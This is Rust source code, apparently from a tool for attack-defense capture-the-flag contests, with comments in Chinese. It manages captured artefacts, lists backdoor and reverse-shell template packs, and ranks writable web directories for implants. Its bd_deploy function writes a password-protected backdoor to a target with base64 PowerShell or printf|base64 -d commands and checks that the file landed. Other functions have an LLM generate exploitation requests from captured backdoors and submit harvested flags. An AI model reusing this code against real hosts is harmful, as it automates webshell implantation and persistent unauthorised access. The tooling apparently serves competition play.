    /// 名 sanitize（[A-Za-z0-9._-] 白名单外替换 `_`，≤64 字符）；内容字节
    /// 帽 256KB（语料文件不是转储仓库）。零网络零调度——不受赛后闸。
    pub fn capture_add(
        &self,
        target_id: Option<&str>,
        kind: &str,
        name: &str,
        content_b64: &str,
        note: Option<&str>,
        source: Option<&str>,
    ) -> Result<serde_json::Value, String> {
        if !capture_kind::ALL.contains(&kind) {
            return Err(format!(
                "未知缴获形态: {kind}（允许 file|response|terminal）"
            ));
        }
        let source = source.unwrap_or(capture_source::TOOL);
        if !capture_source::ALL.contains(&source) {
            return Err(format!("未知缴获来源: {source}（允许 tool|manual）"));
        }
        use base64::Engine as _;
        let content = base64::engine::general_purpose::STANDARD
            .decode(content_b64.trim())
            .map_err(|e| format!("content_b64 非法 base64: {e}"))?;
        if content.is_empty() {
            return Err("缴获内容为空（解码后 0 字节）——空缴获不入库".to_string());
        }
        if content.len() > CAPTURE_CONTENT_BYTES_CAP {
            return Err(format!(
                "缴获内容超帽（≤{CAPTURE_CONTENT_BYTES_CAP} 字节，现 {}）",
                content.len()
            ));
        }
        let name = sanitize_capture_name(name);
        if !name.chars().any(|c| c != '_') {
            return Err(
                "缴获名 sanitize 后为空（无有效安全字符）——至少保留一个字母数字/._- 字符"
                    .to_string(),
            );
        }
        let (tid, _t) = self.resolve_target_anchor(target_id)?;
        let capture_id = new_id("cap");
        let capture = Capture {
            schema_version: SCHEMA_VERSION,
            capture_id: capture_id.clone(),
            target_id: tid,
            kind: kind.to_string(),
            name: name.clone(),
            rel_path: CaptureStore::content_rel_name(&capture_id, &name),
            note: note.map(|s| s.trim().to_string()).filter(|s| !s.is_empty()),
            status: capture_status::STORED.to_string(),
            confirmed_entry_id: None,
            source: source.to_string(),
            created_ms: now_ms(),
        };
        let p = self.require_data_dir()?;
        CaptureStore::store(&p.captures_dir(), &capture, &content)?;
        serde_json::to_value(&capture).map_err(|e| format!("缴获投影失败: {e}"))
    }

    /// 缴获清单（capture_list 臂）：target 缺省当前目标。
    pub fn capture_list(&self, target_id: Option<&str>) -> Result<serde_json::Value, String> {
        let (tid, _t) = self.resolve_target_anchor(target_id)?;
        let p = self.require_data_dir()?;
        let (items, notes) = CaptureStore::list(&p.captures_dir());
        let items: Vec<serde_json::Value> = items
            .iter()
            .filter(|c| c.target_id == tid)
            .map(|c| serde_json::to_value(c).unwrap_or(serde_json::Value::Null))
            .collect();
        Ok(serde_json::json!({
            "target_id": tid,
            "count": items.len(),
            "items": items,
            "notes": notes,
        }))
    }

    /// 缴获确认转入口（capture_confirm 臂）：capture（stored 态）→ 建
    /// Entry(origin=capture, origin_ref=capture_id) + capture 转 confirmed。
    /// url 必填（缴获是证据，入口是行动句柄——转换时操作员点名入口地址）；
    /// title 缺省 = 缴获名；kind 缺省 entry。重复确认诚实拒（一缴获一入口
    /// ——重复入册请重新 capture_add）。
    #[allow(clippy::too_many_arguments)]
    pub fn capture_confirm(
        &self,
        capture_id: &str,
        url: &str,
        kind: Option<&str>,
        title: Option<&str>,
        method: Option<&str>,
        headers: BTreeMap<String, String>,
        body_template: Option<&str>,
        trigger_template: Option<&str>,
    ) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let url = Self::check_entry_text("url", url, 512)?;
        if !url.starts_with("http://") && !url.starts_with("https://") {
            return Err(format!("url 必须是 http(s) 形态: {url}"));
        }
        let mut c = CaptureStore::load(&p.captures_dir(), capture_id)?
            .ok_or_else(|| format!("缴获不存在: {capture_id}"))?;
        if c.status == capture_status::CONFIRMED {
            return Err(format!(
                "缴获已确认转入口（{capture_id} → {}）——一缴获一入口，重复入册请重新 capture_add",
                c.confirmed_entry_id.as_deref().unwrap_or("?")
            ));
        }
        let kind = kind.unwrap_or(entry_kind::ENTRY);
        if !entry_kind::ALL.contains(&kind) {
            return Err(format!("未知入口形态: {kind}（允许 entry|backdoor）"));
        }
        let title = match title {
            Some(t) => Self::check_entry_text("title", t, 128)?,
            None => c.name.clone(),
        };
        let method = http_client::normalize_method(method.unwrap_or("GET"))?;
        let body_template = body_template.unwrap_or("").to_string();
        let probe_fp = Entry::probe_fingerprint(&url, &method, &body_template);
        let now = now_ms();
        let entry = Entry {
            schema_version: SCHEMA_VERSION,
            entry_id: new_id("ent"),
            target_id: c.target_id.clone(),
            kind: kind.to_string(),
            title,
            url,
            method,
            headers,
            body_template,
            trigger_template: trigger_template.unwrap_or("").to_string(),
            exec: None, // 缴获转入口不带执行通道——操作员经 entry_update 补声明
            probe: EntryProbe::default(),
            probe_fp,
            notes: Vec::new(),
            claimed: false,
            origin: entry_origin::CAPTURE.to_string(),
            origin_ref: Some(c.capture_id.clone()),
            created_ms: now,
            updated_ms: now,
        };
        EntryStore::save(&p.entries_dir(), &entry)?;
        c.status = capture_status::CONFIRMED.to_string();
        c.confirmed_entry_id = Some(entry.entry_id.clone());
        CaptureStore::update(&p.captures_dir(), &c)?;
        Ok(serde_json::json!({
            "capture_id": capture_id,
            "entry": entry.project(),
        }))
    }

    /// 目标语境段（研判提示词回灌——机械渲染零 LLM）：当前目标 + 入口清单
    /// 摘要（created 降序帽 8）+ 缴获摘要（created 降序帽 8）。数据目录缺
    /// 席（内存态引擎）= 空段（提示词零增量）。
    pub fn render_target_context(&self) -> String {
        let Ok(p) = self.require_data_dir() else {
            return String::new();
        };
        let tid = self.current_target.lock().clone();
        let (entries, _) = EntryStore::list(&p.entries_dir());
        let entries: Vec<&Entry> = entries.iter().filter(|e| e.target_id == tid).collect();
        let (captures, _) = CaptureStore::list(&p.captures_dir());
        let captures: Vec<&Capture> = captures.iter().filter(|c| c.target_id == tid).collect();
        let targets = self.targets.lock();
        let name = targets
            .by_id(&tid)
            .map(|t| t.name.clone())
            .unwrap_or_else(|| tid.clone());
        let mut s = String::new();
        s.push_str(&format!("当前目标: {name}（{tid}）\n"));
        if !entries.is_empty() {
            s.push_str(&format!("入口清单（{}，新在前，至多 8）:\n", entries.len()));
            for e in entries.iter().rev().take(8) {
                s.push_str(&format!(
                    "- [{}] {} {} {}{}\n",
                    e.kind,
                    e.title,
                    e.method,
                    e.url,
                    if e.claimed { "（已认领）" } else { "" }
                ));
            }
        }
        if !captures.is_empty() {
            s.push_str(&format!(
                "缴获摘要（{}，新在前，至多 8）:\n",
                captures.len()
            ));
            for c in captures.iter().rev().take(8) {
                s.push_str(&format!(
                    "- [{}] {}（{}）{}\n",
                    c.kind,
                    c.name,
                    c.status,
                    c.note.as_deref().unwrap_or("")
                ));
            }
        }
        s
    }

    // -----------------------------------------------------------------------
    // 后门生成与缴获利用（批次 E——语言包模板渲染 + 落点评估 + 部署探活 +
    // 缴获→利用请求候选〔LLM 臂 / 机械兜底〕）
    // -----------------------------------------------------------------------

    /// 语言包清单（lang_list 臂）：`<config>/language/<lang>/bd.tmpl` 逐包
    /// 投影——模板缺席 = has_template false 诚实列不炸清单；目录名排序
    /// （read_dir 顺序是平台实现细节，清单必须确定性）。
    pub fn lang_list(&self) -> Result<serde_json::Value, String> {
        let cfg = self.require_config_dir()?;
        let root = cfg.join("language");
        let mut items = Vec::new();
        let mut notes = Vec::new();
        if !root.is_dir() {
            notes.push(
                "语言包目录缺席（<config>/language/）——bd_deploy/cs_launch 不可用，先部署语言包种子"
                    .to_string(),
            );
            return Ok(serde_json::json!({
                "count": 0,
                "items": items,
                "reserved": {
                    "go": "编译形态二进制臂声明位预留（本期不实现）——语言包 schema 缝：gouchen 语言包消费脚本解释形态模板（bd.tmpl/gd.tmpl 文本渲染），编译语言落二进制臂属异构问题，包 schema 预留声明位不落实现；lang_list/go 不进扩展映射、bd_deploy/asset_push 对 go 诚实报无模板"
                },
                "notes": notes
            }));
        }
        let mut ents: Vec<_> = match std::fs::read_dir(&root) {
            Ok(v) => v.filter_map(|e| e.ok()).collect(),
            Err(e) => return Err(format!("语言包目录读取失败: {e}")),
        };
        ents.sort_by_key(|e| e.file_name());
        for ent in ents {
            if !ent.path().is_dir() {
                continue; // 散文件不进清单（语言包 = 子目录形态）
            }
            let name = ent.file_name().to_string_lossy().to_string();
            let (has, chars) = match std::fs::read_to_string(ent.path().join(BD_TEMPLATE_FILE)) {
                Ok(s) => (true, s.chars().count()),
                Err(_) => (false, 0),
            };
            // 回连执行件（cs.tmpl——反弹 shell 投放件）同包投影：模板在场
            // 且包在投放形态表内才算在册（散包 cs.tmpl 不认）。
            let (cs_has, cs_chars, cs_modes) =
                match std::fs::read_to_string(ent.path().join(CS_TEMPLATE_FILE)) {
                    Ok(s) => match cshell::cs_lang_info(&name) {
                        Some((_, modes)) => (true, s.chars().count(), modes.join("/")),
                        None => (false, s.chars().count(), "未在投放形态表".to_string()),
                    },
                    Err(_) => (false, 0, "-".to_string()),
                };
            items.push(serde_json::json!({
                "lang": name,
                "has_template": has,
                "template_chars": chars,
                "has_cs": cs_has,
                "cs_chars": cs_chars,
                "cs_modes": cs_modes,
            }));
        }
        Ok(serde_json::json!({
            "count": items.len(),
            "items": items,
            "reserved": {
                "go": "编译形态二进制臂声明位预留（本期不实现）——语言包 schema 缝：gouchen 语言包消费脚本解释形态模板（bd.tmpl/gd.tmpl 文本渲染），编译语言落二进制臂属异构问题，包 schema 预留声明位不落实现；lang_list/go 不进扩展映射、bd_deploy/asset_push 对 go 诚实报无模板"
            },
            "notes": notes
        }))
    }

    /// 读语言包模板（bd_deploy 内部——lang 缺席/模板缺席同表错误面）。
    fn load_bd_template(&self, lang: &str) -> Result<String, String> {
        crate::native_plugin::validate_bare_name(lang).map_err(|e| format!("lang 非法: {e}"))?;
        let cfg = self.require_config_dir()?;
        let tmpl = cfg.join("language").join(lang).join(BD_TEMPLATE_FILE);
        if !tmpl.is_file() {
            // 可用包清单一并给出（修面指路）。
            let langs: Vec<String> = match std::fs::read_dir(cfg.join("language")) {
                Ok(rd) => {
                    let mut v: Vec<String> = rd
                        .filter_map(|e| e.ok())
                        .filter(|e| e.path().is_dir())
                        .map(|e| e.file_name().to_string_lossy().to_string())
                        .collect();
                    v.sort();
                    v
                }
                Err(_) => Vec::new(),
            };
            return Err(format!(
                "语言包 {lang} 模板缺席（{}/{}）——已部署语言包: {}",
                lang,
                BD_TEMPLATE_FILE,
                if langs.is_empty() {
                    "无".to_string()
                } else {
                    langs.join("/")
                }
            ));
        }
        std::fs::read_to_string(&tmpl).map_err(|e| format!("模板读取失败: {e}"))
    }

    /// 执行通道「写入 + 读回探活」命令对（bd_deploy / cs_launch exec-drop
    /// 共用真相源——目标侧落盘的字节写入与首 16 字节读回；双壳形态）。
    /// 探活前缀比对取 `b64[..BD_PROBE_BYTES / 3 * 4]`（5 个完整 b64 组——
    /// 第 16 字节跨组不齐，直接比 22 字符确定性假阴性）。
    fn exec_write_probe_cmds(b64: &str, path: &str, shell: &str) -> (String, String) {
        if shell == BD_SHELL_CMD {
            (
                format!(
                    "powershell -nop -c \"[IO.File]::WriteAllBytes('{path}',[Convert]::FromBase64String('{b64}'))\""
                ),
                format!(
                    "powershell -nop -c \"[Convert]::ToBase64String([IO.File]::ReadAllBytes('{path}')[0..{}])\"",
                    BD_PROBE_BYTES - 1
                ),
            )
        } else {
            (
                format!("printf %s '{b64}'|base64 -d>'{path}'"),
                format!("head -c {BD_PROBE_BYTES} '{path}'|base64"),
            )
        }
    }

    /// 探活期望前缀（5 个完整 b64 组 = 15 字节组边界对齐——第 16 字节跨组
    /// 不齐，直接比 22 字符确定性假阴性）。BUG-20261216-006：渲染不足 15
    /// 字节时 b64 短于 20 字符——固定切片越界 panic（写入命令已发出后才
    /// 炸）；钳位取全量 b64，探活语义不变（目标侧读回 = 全文件 b64）。
    fn probe_expect_prefix(b64: &str) -> &str {
        let want = BD_PROBE_BYTES / 3 * 4;
        &b64[..b64.len().min(want)]
    }

    /// 落点评估（bd_site_eval 臂）：机械规则扫侦察快照 file_lines（目录由
    /// 文件相对路径前缀推导），webroot/可写面/临时面三类候选排序输出——
    /// 纯机械零 LLM。候选是「部署参考位」不是「已验证可写」——真实可写性
    /// 以 bd_deploy 写入+读回探活为准；无侦察快照 = 诚实拒（先 recon_run）。
    pub fn bd_site_eval(&self, recon_id: Option<&str>) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let snap = match recon_id.filter(|s| !s.trim().is_empty()) {
            Some(id) => ReconStore::load(&p.recons_dir(), id)?
                .ok_or_else(|| format!("侦察快照不存在: {id}"))?,
            None => {
                let (snaps, _n) = ReconStore::list(&p.recons_dir());
                snaps
                    .last()
                    .cloned()
                    .ok_or_else(|| "无侦察快照——先 recon_run 采集结构快照再评估落点".to_string())?
            }
        };
        // 目录全集 = 文件相对路径的**目录前缀**（最后一段是文件名不是目录
        // ——快照只记文件，目录名从路径前缀逐段推导；单段顶层文件无目录）。
        let mut dirs: std::collections::BTreeSet<String> = Default::default();
        for line in &snap.file_lines {
            let rel = line.split('\t').next().unwrap_or("");
            let segs: Vec<&str> = rel.split('/').filter(|s| !s.is_empty()).collect();
            if segs.len() < 2 {
                continue;
            }
            let mut cur = String::new();
            for seg in &segs[..segs.len() - 1] {
                if !cur.is_empty() {
                    cur.push('/');
                }
                cur.push_str(seg);
                dirs.insert(cur.clone());
            }
        }
        let mut cands: Vec<(i64, String, serde_json::Value)> = dirs
            .iter()
            .filter_map(|d| {
                let (classes, matched) = bd_class_dir(d);
                if classes.is_empty() {
                    return None;
                }
                let base = if classes.contains(&BD_CLASS_WEBROOT) {
                    60
                } else if classes.contains(&BD_CLASS_WRITABLE) {
                    40
                } else {
                    30
                };
                // 深度惩罚（越浅越靠前——部署参考位浅层优先）。
                let score = base - (d.matches('/').count() as i64 + 1) * 2;
                Some((
                    score,
                    d.clone(),
                    serde_json::json!({
                        "path": d,
                        "classes": classes,
                        "score": score,
                        "why": format!("命中段: {}", matched.join("、")),
                    }),
                ))
            })
            .collect();
        cands.sort_by_key(|e| (std::cmp::Reverse(e.0), e.1.clone()));
        let total = cands.len();
        let listed: Vec<serde_json::Value> = cands
            .into_iter()
            .take(BD_SITE_EVAL_ROWS_CAP)
            .map(|e| e.2)
            .collect();
        Ok(serde_json::json!({
            "recon_id": snap.recon_id,
            "root": snap.root,
            "dirs_seen": dirs.len(),
            "total": total,
            "listed": listed.len(),
            "items": listed,
            "notes": [
                "候选 = 机械规则分类参考位（非已验证可写）——真实可写性以 bd_deploy 写入+读回探活为准",
            ],
        }))
    }

    /// 后门部署（bd_deploy 臂）：语言包模板渲染（{pass} 占位直替）→ 经
    /// 执行通道 base64 写入 → 读回探活（前 16 字节 base64 比对）。急停/赛后
    /// 闸在 entry_exec 内同源生效；本臂是插件内动作（宿主安全闸在工具调用
    /// 层已过），探活失败 = 诚实注记不静默（写失败/路径错/权限皆可能——
    /// 现场复核）。
    #[allow(clippy::too_many_arguments)]
    pub fn bd_deploy(
        &self,
        entry_id: &str,
        lang: &str,
        path: &str,
        pass: &str,
        shell: Option<&str>,
        timeout_secs: Option<u64>,
    ) -> Result<serde_json::Value, String> {
        let shell = shell.unwrap_or(BD_SHELL_SH);
        if !BD_SHELLS.contains(&shell) {
            return Err(format!(
                "未知 shell: {shell}（允许 sh|cmd——目标侧命令解释器）"
            ));
        }
        let path = path.trim();
        if path.is_empty() || path.chars().count() > 256 {
            return Err("path 必须非空且 ≤256 字符（目标侧落盘路径）".to_string());
        }
        if path.contains('\'') || path.contains('\r') || path.contains('\n') {
            return Err("path 不能含单引号/换行（写入命令单引号包裹——形态不支持）".to_string());
        }
        let pl = pass.trim();
        if pl.chars().count() < 4 || pl.chars().count() > 64 {
            return Err("pass 必须 4..=64 字符（后门口令——占位直替进模板）".to_string());
        }
        if pl.contains('\'') {
            return Err("pass 不能含单引号（模板引号语境冲突）".to_string());
        }
        // 模板渲染：占位符 ⊆ {pass}（未知占位符 loud 拒——模板手编 typo 在
        // 部署时被看见）；{pass} 直替后字节帽 4KB（b64 后 ≤5462 字符，写入
        // 命令进 EXEC_CMD_CHARS_CAP 帽内）。
        let tmpl = self.load_bd_template(lang)?;
        for ph in crate::model::scan_placeholders(&tmpl) {
            if ph != "pass" {
                return Err(format!(
                    "模板 {lang}/{} 含未知占位符 {{{ph}}}——已知占位符只有 {{pass}}",
                    BD_TEMPLATE_FILE
                ));
            }
        }
        let rendered = tmpl.replace("{pass}", pl);
        if rendered.is_empty() {
            return Err("模板渲染后为空——语言包模板损坏".to_string());
        }
        if rendered.len() > BD_TEMPLATE_RENDER_BYTES_CAP {
            return Err(format!(
                "模板渲染后 {} 字节超帽（≤{BD_TEMPLATE_RENDER_BYTES_CAP}）——语言包过大",
                rendered.len()
            ));
        }
        use base64::Engine as _;
        let b64 = base64::engine::general_purpose::STANDARD.encode(rendered.as_bytes());
        // 写入 + 读回探活命令（双壳形态——目标侧解释器决定命令文本；与
        // cs_launch exec-drop 同源 exec_write_probe_cmds）。
        let (write_cmd, probe_cmd) = Self::exec_write_probe_cmds(&b64, path, shell);
        for c in [&write_cmd, &probe_cmd] {
            if c.chars().count() > EXEC_CMD_CHARS_CAP {
                return Err(format!(
                    "执行通道命令超帽（≤{EXEC_CMD_CHARS_CAP} 字符，现 {}）——模板过大",
                    c.chars().count()
                ));
            }
        }
        let mut notes = Vec::new();
        let w = self.entry_exec(entry_id, &write_cmd, timeout_secs, None)?;
        let wcode = w.get("code").and_then(|v| v.as_u64()).unwrap_or(0);
        // 探活：HTTP 收到响应 ≠ 落盘成功——读回比对才算数。比较前缀取前
        // 15 字节 = 5 个完整 b64 组（20 字符，组边界对齐）——16 字节里第
        // 16 字节跨组不齐（全量 b64 的第 21-22 字符混入第 17 字节高位，
        // 与单独编码 16 字节的补零位不同），直接比 22 字符会确定性假阴性；
        // sh 侧 GNU base64 单行输出。
        let expect = Self::probe_expect_prefix(&b64); // BUG-20261216-006：钳位防微小模板切片越界
        let pr = match self.entry_exec(entry_id, &probe_cmd, timeout_secs, None) {
            Ok(v) => v,
            Err(e) => {
                notes.push(format!("读回探活执行失败: {e}"));
                serde_json::json!({ "code": 0, "output": "" })
            }
        };
        let pout = pr
            .get("output")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .trim();
        let probe_ok = !pout.is_empty() && pout.starts_with(expect);
        if !probe_ok {
            notes.push(
                "读回探活未命中（写失败/路径错/权限/base64 换行包装皆可能）——现场复核目标侧路径"
                    .to_string(),
            );
            if pout.is_empty() {
                notes.push("读回输出为空——目标侧文件多半未落盘".to_string());
            }
        }
        notes.push("如需入册经 entry_add（kind=backdoor，url=部署路径的 Web 可达地址，exec 段照语言包参数声明）".to_string());
        Ok(serde_json::json!({
            "entry_id": entry_id,
            "lang": lang,
            "path": path,
            "shell": shell,
            "pass_chars": pl.chars().count(),
            "rendered_chars": rendered.chars().count(),
            "write_code": wcode,
            "probe_ok": probe_ok,
            "probe_output": pout.chars().take(64).collect::<String>(),
            "notes": notes,
        }))
    }

    /// 缴获→利用请求候选（capture_leverage 臂）：缴获内容（后门/源码）→
    /// 利用请求候选。LLM 臂走宿主 llm_complete（lane=small 杂务链；同步
    /// 阻塞——自持线程直呼不占宿主 async executor）；宿主未接线/模型失败/
    /// 输出不可解析 → 已知形态机械兜底直出（参数名从缴获内容机械抠取）。
    /// 候选只给引用不自动执行——落入口走 entry_update（UI 一键）。
    pub fn capture_leverage(
        &self,
        capture_id: &str,
        url: Option<&str>,
    ) -> Result<serde_json::Value, String> {
        // 急停前置直查（与探活/提交臂同构——LLM 臂是外部调用，fail-fast
        // 在进线程前；JudgeFail::Estop 臂仍是纵深防御）。
        if self.estop.load(Ordering::SeqCst) {
            return Err("急停冻结中——先释放急停再生成利用候选".to_string());
        }
        let p = self.require_data_dir()?;
        let c = CaptureStore::load(&p.captures_dir(), capture_id)?
            .ok_or_else(|| format!("缴获不存在: {capture_id}"))?;
        let content = CaptureStore::read_content(&p.captures_dir(), &c.rel_path)?;
        let text = String::from_utf8_lossy(&content);
        if text.trim().is_empty() {
            return Err("缴获内容解码后为空白——无利用面可分析".to_string());
        }
        let excerpt: String = text.chars().take(LEVERAGE_EXCERPT_CHARS_CAP).collect();
        let url = url.map(str::trim).filter(|s| !s.is_empty());
        // LLM 臂：自持线程同步等（宿主 llm_complete 契约——禁宿主 async
        // executor 线程直呼；join 无超时但宿主调用自带 timeout_ms 闸）。
        // 只搬 name/kind 克隆进线程——c 与 text 后续兜底臂还要用。
        let llm_attempt = {
            let host = *self.host;
            let name_owned = c.name.clone();
            let kind_owned = c.kind.clone();
            let url_owned = url.map(str::to_string);
            std::thread::spawn(move || {
                let req = serde_json::json!({
                    "lane": "small",
                    "messages": [{
                        "role": "user",
                        "content": leverage_prompt(&name_owned, &kind_owned, &excerpt, url_owned.as_deref()),
                    }],
                    "max_tokens": LEVERAGE_MAX_TOKENS,
                    "timeout_ms": LEVERAGE_TIMEOUT_MS,
                })
                .to_string();
                judge::host_llm_complete(&host, "gouchen", &req)
            })
            .join()
        };
        let mut notes = Vec::new();
        let candidate = match llm_attempt {
            Ok(Ok(reply)) => match leverage_parse(&reply.content, &c.name, url) {
                Some(mut cand) => {
                    let base = cand
                        .get("reason")
                        .and_then(|v| v.as_str())
                        .unwrap_or("")
                        .to_string();
                    let model_tag = reply.model.as_deref().unwrap_or("");
                    cand["reason"] = serde_json::json!(if model_tag.is_empty() {
                        base
                    } else {
                        format!("{base}（模型 {model_tag}）")
                    });
                    notes.push(format!(
                        "LLM 候选生成（lane=small，token in {} out {}）",
                        reply.input_tokens, reply.output_tokens
                    ));
                    (cand, crate::model::leverage_source::LLM.to_string())
                }
                None => {
                    notes.push("模型输出不可解析为候选 JSON——机械兜底直出".to_string());
                    leverage_mechanical(&c.name, &text, url)
                }
            },
            Ok(Err(judge::JudgeFail::Estop)) => {
                return Err("急停冻结中——先释放急停再生成利用候选".to_string());
            }
            Ok(Err(judge::JudgeFail::NotWired)) => {
                notes.push("宿主 llm_complete 未接线——机械兜底直出".to_string());
                leverage_mechanical(&c.name, &text, url)
            }
            Ok(Err(judge::JudgeFail::ModelFailed(e))) => {
                notes.push(format!("模型调用失败（{e}）——机械兜底直出"));
                leverage_mechanical(&c.name, &text, url)
            }
            Ok(Err(judge::JudgeFail::Invalid(e))) => {
                notes.push(format!("请求组装被宿主拒（{e}）——机械兜底直出"));
                leverage_mechanical(&c.name, &text, url)
            }
            Err(_join) => {
                notes.push("LLM 线程异常退出——机械兜底直出".to_string());
                leverage_mechanical(&c.name, &text, url)
            }
        };
        let (cand, source) = candidate;
        Ok(serde_json::json!({
            "capture_id": capture_id,
            "source": source,
            "candidate": cand,
            "notes": notes,
        }))
    }

    // -----------------------------------------------------------------------
    // 得分物与提交通道（批次 D——flag 台账/提交/重试帽 + 通道配置/自检 +
    // 规则试跑/调优统计）
    // -----------------------------------------------------------------------

    /// 收割登记（flag_add 臂）：得分物入台账（pending 态）。同目标同内容
    /// 去重（重复收割是注记场景不是新条目——一条 flag 一个身份）；零网络
    /// 零调度——不受赛后闸（赛后复盘补录台账是设计内场景）。
    pub fn flag_add(
        &self,
        target_id: Option<&str>,
        content: &str,
        round: Option<&str>,
    ) -> Result<serde_json::Value, String> {
        let content = Self::check_entry_text("content", content, FLAG_CONTENT_CHARS_CAP)?;
        let round = match round {
            Some(r) if !r.trim().is_empty() => Some(Self::check_entry_text("round", r, 32)?),
            _ => None,
        };
        let (tid, _t) = self.resolve_target_anchor(target_id)?;
        let p = self.require_data_dir()?;
        let (existing, _notes) = FlagStore::list(&p.flags_dir());
        if let Some(dup) = existing
            .iter()
            .find(|f| f.target_id == tid && f.content == content)
        {
            return Err(format!(
                "该目标已登记同内容得分物（{}）——重复收割请对原条目注记，不另立新条",
                dup.flag_id
            ));
        }
        let now = now_ms();
        let flag = crate::model::Flag {
            schema_version: SCHEMA_VERSION,
            flag_id: new_id("flg"),
            target_id: tid,
            content,
            state: flag_state::PENDING.to_string(),
            attempts: 0,
            last_error: None,
            channel_at_ms: None,
            last_resp: None,
            note: None,
            round,
            first_seen_ms: now,
            updated_ms: now,
        };
        FlagStore::save(&p.flags_dir(), &flag)?;
        Ok(flag.project())
    }

    /// 得分物台账（flag_list 臂）：target 缺省 = 全目标；按状态计数汇总。
    /// 读面——不受赛后闸。
    pub fn flag_list(&self, target_id: Option<&str>) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let tid = match target_id {
            Some(t) => Some(self.resolve_target_anchor(Some(t))?.0),
            None => None,
        };
        let (flags, notes) = FlagStore::list(&p.flags_dir());
        let mut counts: BTreeMap<&str, u64> = BTreeMap::new();
        let items: Vec<serde_json::Value> = flags
            .iter()
            .filter(|f| tid.as_deref().is_none_or(|t| f.target_id == t))
            .map(|f| {
                *counts.entry(f.state.as_str()).or_insert(0) += 1;
                f.project()
            })
            .collect();
        Ok(serde_json::json!({
            "flags": items,
            "counts": counts,
            "notes": notes,
        }))
    }

    /// 提交（flag_submit 臂）：显式 flag_ids（pending|failed——failed 是
    /// 重试帽耗尽条目的人工重提）或缺省 = 当前目标全部 pending 条目
    /// （「pending 一键」；submitted = 平台已收单不重复提交）。
    /// 罩 estop（入口 + 逐项前置——半途置位返回已完成部分，剩余条目停台账）
    /// 与赛后闸（提交 = 调度类网络动作）。凭据别名在场 → 先取原文（一次
    /// 取回全批共用；失败整批诚实拒——拿不到 token 提交出去的是占位符
    /// 文本）。提交语义：任何 HTTP 响应 = 平台收单 → submitted（裁定归
    /// 平台——回执预览落台账 last_resp，accepted/rejected 走 flag_backfill
    /// 人工回填）；传输失败 → attempts+1，帽
    /// {FLAG_ATTEMPTS_CAP} 耗尽 → failed 终态 + key_event。串行逐条提交
    /// （计划 D1 并发帽 ≤4 的保守形态——estop 逐项停车语义在此形态下最简）。
    pub fn flag_submit(&self, flag_ids: Option<&[String]>) -> Result<serde_json::Value, String> {
        self.require_data_dir()?;
        if self.estop.load(Ordering::SeqCst) {
            return Err("急停冻结中——先释放急停再提交".to_string());
        }
        self.ensure_match_live()?;
        let p = self.require_data_dir()?;
        let channel = ChannelStore::load(&p.channel_file())?;
        if channel.url.trim().is_empty() {
            return Err("提交通道未配置——先 channel_set 配置提交地址".to_string());
        }
        let (all, notes) = FlagStore::list(&p.flags_dir());
        // 可提交面：pending（未收单）+ failed（重试帽耗尽的传输失败——显式
        // 点名可再试，人工判断网络恢复后的重提是操作员意志）。submitted
        // = 平台已收单，不重复提交（重复提交在部分平台吃罚分；真要重提
        // 是人工回填场景）；accepted/rejected 终态同理拒。
        let submittable = |f: &crate::model::Flag| {
            matches!(f.state.as_str(), flag_state::PENDING | flag_state::FAILED)
        };
        // 缺省批 = 当前目标全部 pending（计划 §web_flag：批量提交「pending
        // 一键」——已收单条目与帽耗尽条目都不自动带）。
        let batch: Vec<crate::model::Flag> = match flag_ids {
            Some(ids) => {
                let mut out = Vec::new();
                for id in ids {
                    let f = all
                        .iter()
                        .find(|f| &f.flag_id == id)
                        .ok_or_else(|| format!("得分物不存在: {id}"))?;
                    if !submittable(f) {
                        return Err(format!(
                            "得分物 {} 不可提交（state={}——平台已收单或已终态条目不重复提交）",
                            f.flag_id, f.state
                        ));
                    }
                    out.push(f.clone());
                }
                out
            }
            None => {
                let (tid, _t) = self.resolve_target_anchor(None)?;
                all.into_iter()
                    .filter(|f| f.target_id == tid && f.state == flag_state::PENDING)
                    .collect()
            }
        };
        if batch.is_empty() {
            return Ok(serde_json::json!({
                "submitted": 0, "failed": 0, "parked": false, "items": [],
                "note": "无可提交条目（当前目标无 pending 得分物——平台已收单/终态/重试帽耗尽条目不自动带；帽耗尽条目可显式点名 flag_ids 重试）",
            }));
        }
        // 凭据取回放在批次确定之后——空批不花 vault 往返，也不让「凭据
        // 问题」掩盖「无可提交条目」（两个都是诚实结论，先到的那个该是
        // 更根本的那个）。
        let token = if channel.vault_alias.is_empty() {
            None
        } else {
            Some(
                crate::vault::host_secret_get(self.host, &channel.vault_alias)
                    .map_err(|e| e.message(&channel.vault_alias))?,
            )
        };
        let total_ms = channel.effective_timeout_secs() * 1000;
        let mut items = Vec::new();
        let mut ok_n = 0u32;
        let mut fail_n = 0u32;
        let mut parked = false;
        for mut f in batch {
            // 逐项前置停车（estop 半途置位 → 已提交的不撤回，剩余停台账）。
            if self.estop.load(Ordering::SeqCst) {
                parked = true;
                break;
            }
            let tid = f.target_id.clone();
            let url = channel.render_url(&f.content, &tid, token.as_deref());
            let body = channel.render_body(&f.content, &tid, token.as_deref());
            let body_opt = if body.is_empty() {
                None
            } else {
                Some(body.as_str())
            };
            match http_client::execute(
                &channel.method,
                &url,
                &channel.headers,
                body_opt,
                http_client::CONNECT_TIMEOUT_MS,
                total_ms,
            ) {
                Ok(resp) => {
                    // 回执证据面：响应体截断预览落台账 + 随结果返回（裁定
                    // 文本原样呈现不解析——accepted/wrong/duplicate 等平台
                    // 词由操作员/AI 读后走 flag_backfill 回填，解析各平台
                    // 回执格式不在引擎职责内）。e2e 现场纪律：回执在场，
                    // 无需上计分板对账。
                    let resp_chars = resp.body.chars().count();
                    let resp_preview: String = resp
                        .body
                        .chars()
                        .take(crate::model::FLAG_RESP_PREVIEW_CHARS_CAP)
                        .collect();
                    let resp_truncated = resp_chars > crate::model::FLAG_RESP_PREVIEW_CHARS_CAP;
                    f.state = flag_state::SUBMITTED.to_string();
                    f.last_error = None;
                    f.channel_at_ms = Some(now_ms());
                    f.last_resp = Some(resp_preview.clone());
                    f.updated_ms = now_ms();
                    ok_n += 1;
                    let payload = serde_json::json!({
                        "flag_id": f.flag_id, "target_id": tid, "http_code": resp.code,
                        "resp_body": resp_preview, "resp_truncated": resp_truncated,
                    });
                    self.key_event(event_type::FLAG_SUBMITTED, Some(tid.as_str()), payload);
                    items.push(serde_json::json!({
                        "flag_id": f.flag_id, "state": f.state, "http_code": resp.code,
